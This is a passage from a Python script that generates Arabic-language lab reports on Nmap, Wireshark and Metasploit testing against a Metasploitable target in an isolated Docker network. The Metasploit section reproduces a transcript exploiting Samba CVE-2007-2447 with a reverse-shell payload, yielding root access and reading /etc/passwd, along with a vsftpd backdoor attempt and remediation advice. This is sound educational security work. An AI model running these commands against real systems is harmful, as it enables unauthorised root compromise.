Frame 293  Telnet  msfadmin
Frame 295  Telnet  id; uname -a; exit</pre>
       <p class="small muted" style="margin-top:5px">مقتطف مباشر من تحليل الحزم في <span class="mono" dir="ltr">pcap/lab_traffic.pcap</span> — التقرير الكامل: <span class="mono" dir="ltr">Wireshark_Report.pdf</span>.</p></div>'''
    + '<div class="two" style="margin-top:10px">'
    + '''<div class="card" style="margin:0"><h3>أدلة المرحلة</h3>
       <ul class="bul">
         <li><span class="mono" dir="ltr">pcap/lab_traffic.pcap</span> — ملف الالتقاط الأصلي (54 KB · 299 حزمة)</li>
         <li><span class="mono" dir="ltr">data/pcap.json</span> — ملخص البروتوكولات والمحادثات وجلسات FTP/Telnet</li>
         <li><span class="mono" dir="ltr">evidence/wireshark_main.png</span> · <span class="mono" dir="ltr">wireshark_follow.png</span> · <span class="mono" dir="ltr">wireshark_ftp_pass.png</span></li>
         <li>التقرير: <span class="mono" dir="ltr">Wireshark_Report.pdf</span></li>
       </ul></div>'''
    + '''<div class="card" style="margin:0"><h3>حدود التحليل</h3>
       <ul class="bul">
         <li>الالتقاط غطّى نافذة زمنية قصيرة (10.8 ث) أثناء جلسات محددة، ولا يمثّل كل حركة الشبكة على مدار اليوم.</li>
         <li>لم يلزم أي مفتاح فك تشفير لأن البروتوكولات المرصودة (FTP · Telnet · HTTP) نصية بالكامل.</li>
         <li>ملف PCAP هو الدليل الخام؛ كل الأرقام في هذا التقرير مستخرجة منه مباشرة عبر <span class="mono" dir="ltr">tshark</span>.</li>
       </ul></div>'''
    + '</div>'
    + '<div class="callout amber"><b>الأثر الأمني:</b> أي جهاز على الشبكة المعزولة يمكنه التقاط الجلسة نفسها وقراءة كلمة مرور <span class="mono" dir="ltr">msfadmin</span> وإعادة استخدامها على FTP وTelnet معًا — وهذا ما يجعل التشفير (SSH · SFTP/FTPS · HTTPS) أولوية قصوى.</div>'
)

# =====================================================================
# 3. METASPLOIT REPORT  (3 pages)
# =====================================================================
msf_transcript = """msf > use exploit/multi/samba/usermap_script
msf exploit(multi/samba/usermap_script) > set RHOSTS 172.28.0.10
RHOSTS => 172.28.0.10
msf exploit(multi/samba/usermap_script) > set LHOST 172.28.0.1
LHOST => 172.28.0.1
msf exploit(multi/samba/usermap_script) > set LPORT 4445
LPORT => 4445
msf exploit(multi/samba/usermap_script) > set PAYLOAD cmd/unix/reverse
PAYLOAD => cmd/unix/reverse
msf exploit(multi/samba/usermap_script) > run
[*] Started reverse TCP double handler on 172.28.0.1:4445
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command shell session 1 opened (172.28.0.1:4445 -> 172.28.0.10:41284) at 2026-12-13 15:13:38 -0500

id
uid=0(root) gid=0(root)
hostname
metasploitable
cat /etc/passwd | head -3
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/usr/sbin:/bin/sh"""

vsftpd_excerpt = """[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.
[!] 172.28.0.10:21 - The port used by the backdoor bind listener is already open. Trying...
[-] 172.28.0.10:21 - The service on port 6200/TCP does not appear to be a fresh shell. Already exploited?
[-] 172.28.0.10:21 - Exploit aborted due to failure: none: Backdoor already in-use"""

msf_p1 = (
    header(
        "CyberLab · Metasploit Framework 6.4.135",
        "تقرير اختبار الاستغلال — Metasploit",
        "الخطوة 4: اختبار ثغرة Samba المستخلصة من نتائج OpenVAS داخل البيئة المعملية المصرّح بها، وتوثيق الخطوات والنتيجة.",
        [
            'الوحدة: <b class="mono ltr">exploit/multi/samba/usermap_script</b>',
            'الهدف: <b class="mono ltr">172.28.0.10:445</b>',
            'المهاجم: <b class="mono ltr">172.28.0.1:4445</b>',
            'النتيجة: <b style="color:#34d399">root shell</b>',
            'التاريخ: <b>13 ديسمبر 2026</b>',
        ],
    )
    + '<div class="kpis">'
    + kpi("root", "وصول مؤكد uid=0(root)", "#34d399")
    + kpi("CVE-2007-2447", "الثغرة المستهدفة", "#fb7185")
    + kpi("10.0", "تقييم NVD (OpenVAS NVT 6.0)", "#fb923c")
    + kpi("1", "جلسة ناجحة", "#a78bfa")
    + '</div>'
    + '''<div class="card">
  <h3>الثغرة المختارة من مخرجات OpenVAS</h3>
  <p class="small" style="margin-bottom:7px">ظهرت خدمة <span class="mono" dir="ltr">Samba 3.0.20-Debian</span> على المنفذ 445 في نتائج Nmap وOpenVAS. اختيرت ثغرة <span class="mono" dir="ltr">usermap_script</span> لأنها عن بُعد، بدون مصادقة، وتؤدي مباشرة إلى صلاحيات root، مع وجود وحدة Metasploit مستقرة.</p>
  <table>
    <colgroup><col style="width:24%"><col style="width:26%"><col style="width:24%"><col style="width:26%"></colgroup>
    <thead><tr><th>الثغرة</th><th>الخدمة / المنفذ</th><th>المعرّف</th><th>التقييم</th></tr></thead>
    <tbody>
      <tr><td><b>Samba usermap_script Command Execution</b></td><td class="mono">Samba 3.0.20-Debian · 445/tcp</td><td class="mono" style="color:#fb7185">CVE-2007-2447</td><td>NVD <b>10.0</b> حرجة · OpenVAS NVT <b>6.0</b> متوسطة</td></tr>
    </tbody>
  </table>
</div>'''
    + '''<div class="card">
  <h3>التحقق من توافق الوحدة مع الثغرة وإصدار الخدمة</h3>
  <table>
    <colgroup><col style="width:22%"><col style="width:28%"><col style="width:22%"><col style="width:28%"></colgroup>
    <thead><tr><th>الوحدة</th><th>الإصدار المستهدف</th><th>الرتبة / المنصة</th><th>الإعدادات</th></tr></thead>
    <tbody>
      <tr><td class="mono" style="font-size:8px">exploit/multi/samba/usermap_script</td><td class="mono">Samba 3.0.20-Debian — مطابق تمامًا لما كشفه Nmap</td><td>Excellent · Unix</td><td class="mono" style="font-size:8px">RHOSTS=172.28.0.10 · LHOST=172.28.0.1 · LPORT=4445 · PAYLOAD=cmd/unix/reverse</td></tr>
    </tbody>
  </table>
</div>'''
    + '''<div class="card">
  <h3>خطوات الاختبار المنفَّذة</h3>
  <div class="steps">
    <div class="step"><i>STEP 01</i><b>اختيار الوحدة</b><span>use exploit/multi/samba/usermap_script</span></div>
    <div class="step"><i>STEP 02</i><b>تهيئة الخيارات</b><span>RHOSTS · LHOST · LPORT · PAYLOAD</span></div>
    <div class="step"><i>STEP 03</i><b>التنفيذ</b><span>run — بدء المستمع الخلفي</span></div>
    <div class="step"><i>STEP 04</i><b>فتح الجلسة</b><span>Command shell session 1 opened</span></div>
    <div class="step"><i>STEP 05</i><b>التحقق والتوثيق</b><span>id · hostname · cat /etc/passwd</span></div>
  </div>
</div>'''
    + '<div class="callout violet"><b>ملاحظة منهجية:</b> الاختبار نُفّذ داخل شبكة Docker المعزولة <span class="mono" dir="ltr">172.28.0.0/24</span> فقط، وفق تصريح المعمل الجامعي، دون أي هدف خارج النطاق.</div>'
    + '<div class="two" style="margin-top:10px">'
    + '''<div class="card" style="margin:0"><h3>لماذا Samba usermap_script؟</h3>
       <ul class="bul">
         <li>ظهرت الخدمة في Nmap على <span class="mono" dir="ltr">445/tcp</span> وفي OpenVAS ضمن النتيجة <span class="mini">Samba 3.0.0 &lt;= 3.0.25rc3 MS-RPC Remote Shell Command Execution Vulnerability</span>.</li>
         <li>الوحدة <span class="mono" dir="ltr">exploit/multi/samba/usermap_script</span> تستهدف الإصدار ذاته <span class="mono" dir="ltr">Samba 3.0.20-Debian</span>.</li>
         <li>لا تتطلب بيانات مصادقة صحيحة، وتتيح تنفيذ أوامر عن بُعد مباشرة.</li>
         <li>نتيجتها قابلة للتكرار داخل المعمل ومباشرة الوصول إلى <span class="mono" dir="ltr">root</span>.</li>
       </ul></div>'''
    + '''<div class="card" style="margin:0"><h3>بطاقة الجلسة الناتجة</h3>
       <table>
         <tbody>
           <tr><td style="width:30%"><b>رقم الجلسة</b></td><td class="mono">1 · Command shell</td></tr>
           <tr><td><b>الاتصال</b></td><td class="mono">172.28.0.1:4445 → 172.28.0.10:41284</td></tr>
           <tr><td><b>الصلاحيات</b></td><td class="mono">uid=0(root) gid=0(root)</td></tr>
           <tr><td><b>المضيف</b></td><td class="mono">metasploitable</td></tr>
           <tr><td><b>الوحدة / الحمولة</b></td><td class="mono">multi/samba/usermap_script · cmd/unix/reverse</td></tr>
           <tr><td><b>وقت الفتح</b></td><td class="mono">2026-12-13 15:13:38 -0500</td></tr>
         </tbody>
       </table></div>'''
    + '</div>'
)

msf_p2 = (
    '<h2 class="sec">الأدلة العملية ونتيجة الاختبار</h2>'
    + shot("report/assets/msf_terminal_wide.png", "طرفية Metasploit — تنفيذ الاستغلال وفتح جلسة root", "msfconsole 6.4.135", wide=True)
    + '<div class="card" style="margin-top:10px"><h3>سجل الجلسة (مقتطف حقيقي)</h3>'
    + f'<pre class="code" style="font-size:7.9px;margin:3px 0 0">{esc(msf_transcript)}</pre></div>'
    + '<div class="verdict"><div class="ic">✓</div><div><b>النتيجة: نجح اختبار الاستغلال</b>'
    + '<span>تم فتح جلسة أوامر بصلاحيات الجذر على الهدف، وأكدت الأوامر <span class="mono" dir="ltr">id → uid=0(root)</span> و<span class="mono" dir="ltr">hostname → metasploitable</span> أن الجلسة على الجهاز المستهدف فعلًا.</span></div></div>'
    + '''<div class="card">
  <h3>التحقق من الاستغلال — الأوامر والمخرجات</h3>
  <table>
    <colgroup><col style="width:26%"><col style="width:36%"><col style="width:38%"></colgroup>
    <thead><tr><th>الأمر المنفَّذ</th><th>المخرجات الفعلية</th><th>الدلالة</th></tr></thead>
    <tbody>
      <tr><td class="mono">id</td><td class="mono" style="color:#34d399">uid=0(root) gid=0(root)</td><td>تنفيذ بصلاحيات الجذر الكاملة</td></tr>
      <tr><td class="mono">hostname</td><td class="mono">metasploitable</td><td>الجلسة على الجهاز الهدف الصحيح</td></tr>
      <tr><td class="mono">cat /etc/passwd | head -3</td><td class="mono">root:x:0:0:root:/root:/bin/bash …</td><td>قراءة ملفات النظام ممكنة دون قيود</td></tr>
    </tbody>
  </table>
  <p class="small muted" style="margin-top:6px">المخرجات مقتطفة حرفيًا من سجل الجلسة أعلاه (<span class="mono" dir="ltr">logs/msf_tmux_pane.txt</span>).</p>
</div>'''
)

msf_p3 = (
    '<h2 class="sec">التحليل والمسار البديل</h2>'
    + '''<div class="card"><h3>لماذا نجح الاختبار؟</h3>
  <ul class="bul">
    <li><b>تطابق الإصدار:</b> الخدمة على المنفذ 445 هي <span class="mono" dir="ltr">Samba 3.0.20-Debian</span> وهي الإصدار الذي تستهدفه الوحدة.</li>
    <li><b>ثغرة دون مصادقة:</b> CVE-2007-2447 تُستغل عبر اسم مستخدم خبيث دون الحاجة لبيانات دخول صحيحة.</li>
    <li><b>نجاح الحمولة:</b> الحمولة <span class="mono" dir="ltr">cmd/unix/reverse</span> أعادت اتصالًا عكسيًا إلى <span class="mono" dir="ltr">172.28.0.1:4445</span> وفتحت الجلسة رقم 1.</li>
    <li><b>تأكيد الصلاحيات:</b> <span class="mono" dir="ltr">id</span> أعاد <span class="mono" dir="ltr">uid=0(root)</span> وقراءة <span class="mono" dir="ltr">/etc/passwd</span> نجحت.</li>
  </ul></div>'''
    + '''<div class="card">
  <h3>لماذا لم نعتمد vsftpd رغم تأكيد ثغرتها؟</h3>
  <p class="small">ثغرة <span class="mono" dir="ltr">vsftpd 2.3.4</span> (CVE-2011-2523) مؤكدة بـ Nmap NSE الذي أعاد <span class="mono" dir="ltr">uid=0(root)</span>، لكن وحدة Metasploit في هذا الإصدار رفضت أسلوب الحمولة التفاعلي القديم، ثم أصبح منفذ الباب الخلفي 6200 مشغولًا من محاولة سابقة. لذلك اختير Samba كمسار أكثر استقرارًا وقابلية للتكرار، مع توثيق المحاولة البديلة كدليل إضافي.</p>
  <pre class="code" style="margin:5px 0 3px">''' + esc(vsftpd_excerpt) + '''</pre>
  <p class="small muted" style="margin:0">مقتطف من <span class="mono" dir="ltr">logs/msf_vsftpd2.log</span> — سجل محفوظ ضمن الأدلة.</p>
</div>'''
    + '''<div class="card">
  <h3>مقارنة المسارين</h3>
  <table>
    <colgroup><col style="width:20%"><col style="width:42%"><col style="width:38%"></colgroup>
    <thead><tr><th>المعيار</th><th>Samba — المسار المعتمد</th><th>vsftpd — المسار البديل</th></tr></thead>
    <tbody>
      <tr><td><b>الوحدة</b></td><td class="mono" style="font-size:7.6px">exploit/multi/samba/usermap_script</td><td class="mono" style="font-size:7.6px">exploit/unix/ftp/vsftpd_234_backdoor</td></tr>
      <tr><td><b>حالة الخدمة</b></td><td>المنفذ 445 مفتوح ومتاح للاستغلال</td><td>منفذ الباب الخلفي 6200 مشغول من محاولة سابقة</td></tr>
      <tr><td><b>النتيجة</b></td><td style="color:#34d399"><b>جلسة root مؤكدة</b></td><td>لا جلسة جديدة — <span class="mono" dir="ltr">no session was created</span></td></tr>
      <tr><td><b>القرار</b></td><td>اعتماد المسار وتوثيق الأدلة</td><td>توثيق المحاولة كدليل إضافي فقط</td></tr>
    </tbody>
  </table>
</div>'''
    + '<div class="two">'
    + '''<div class="card" style="margin:0"><h3>كيف تُغذّي النتائج التقرير النهائي؟</h3>
       <ul class="bul">
         <li>تثبت المخرجات العملية أن الثغرات النظرية في OpenVAS قابلة للاستغلال فعليًا.</li>
         <li>تؤكد أن الوصول إلى root ممكن عبر خدمة ملفات قديمة دون أي تفاعل من المستخدم.</li>
         <li>ترفع تقدير المخاطر (السرية والسلامة والتوافر) وتبرز أولوية إيقاف Samba 3 وتحديثه.</li>
       </ul></div>'''
    + '''<div class="card" style="margin:0"><h3>أدلة المرحلة</h3>
       <ul class="bul">
         <li><span class="mono" dir="ltr">logs/msf_samba.log</span> · <span class="mono" dir="ltr">logs/msf_samba_clean.log</span></li>
         <li><span class="mono" dir="ltr">logs/msf_tmux_pane.txt</span> — نص الجلسة</li>
         <li><span class="mono" dir="ltr">logs/msf_vsftpd2.log</span> — المسار البديل</li>
         <li><span class="mono" dir="ltr">evidence/msf_terminal.png</span> · <span class="mono" dir="ltr">scripts/msf_samba.rc</span></li>
         <li>التقرير: <span class="mono" dir="ltr">Metasploit_Report.pdf</span></li>
       </ul></div>'''
    + '</div>'
    + '''<div class="card">
  <h3>المعالجة المقترحة بناءً على نتيجة الاختبار</h3>
  <ul class="bul">
    <li><b>ترقية Samba فورًا</b> إلى إصدار مدعوم، أو تعطيل الخدمة مؤقتًا إلى حين الترقية، وتقييد منفذي 139/445 على الشبكات الموثوقة فقط.</li>
    <li><b>إزالة/ترقية vsftpd 2.3.4</b> — الإصدار يحتوي بابًا خلفيًا معروفًا (CVE-2011-2523) ولا يجوز إبقاؤه.</li>
    <li><b>إلغاء بيانات الدخول الافتراضية msfadmin</b> وتطبيق سياسة كلمات مرور قوية، مع تعطيل Telnet واستبداله بـ SSH.</li>
    <li><b>اختبار الانحدار:</b> إعادة تشغيل الوحدة نفسها بعد الترقية للتأكد من إغلاق الثغرة وعدم عودة الجلسة.</li>
  </ul>
</div>'''
    + '<div class="callout red"><b>الأثر على تقييم المخاطر:</b> نجاح الاستغلال عمليًا يرفع تقييم ثغرة Samba من «نظرية» إلى «مستغلة ومؤكدة»، ويثبت أن سرية الملفات وسلامتها وتوافر الخدمة كلها مهددة بوصول كامل لصلاحيات الجذر.</div>'
)

# =====================================================================
# write HTML + render PDF
# =====================================================================
JOBS = [
    ("scans/Nmap_Report.html", "scans/Nmap_Report.pdf", "تقرير Nmap — CyberLab", [nmap_p1, nmap_p2, nmap_p3]),
    ("pcap/Wireshark_Report.html", "pcap/Wireshark_Report.pdf", "تقرير Wireshark — CyberLab", [ws_p1, ws_p2, ws_p3]),
    ("logs/Metasploit_Report.html", "logs/Metasploit_Report.pdf", "تقرير Metasploit — CyberLab", [msf_p1, msf_p2, msf_p3]),
]

opts = Options()
opts.binary_location = "/usr/bin/chromium"
for a in ["--headless=new", "--no-sandbox", "--disable-gpu", "--hide-scrollbars",
          "--window-size=794,1123", "--allow-file-access-from-files"]:
    opts.add_argument(a)

for html_rel, pdf_rel, title, pages in JOBS:
    hp = ROOT / html_rel
    pp = ROOT / pdf_rel
    hp.write_text(page(title, pages), encoding="utf-8")
    d = webdriver.Chrome(service=Service("/usr/bin/chromedriver"), options=opts)
    d.set_window_size(794, 1123)
    d.get(f"file://{hp}")
    time.sleep(2.5)
    res = d.execute_cdp_cmd("Page.printToPDF", {
        "printBackground": True, "preferCSSPageSize": True,
        "displayHeaderFooter": False, "scale": 1.0,
    })
    pp.write_bytes(base64.b64decode(res["data"]))
    d.quit()
    print(f"saved {pdf_rel} {pp.stat().st_size // 1024} KB · html {hp.stat().st_size // 1024} KB")
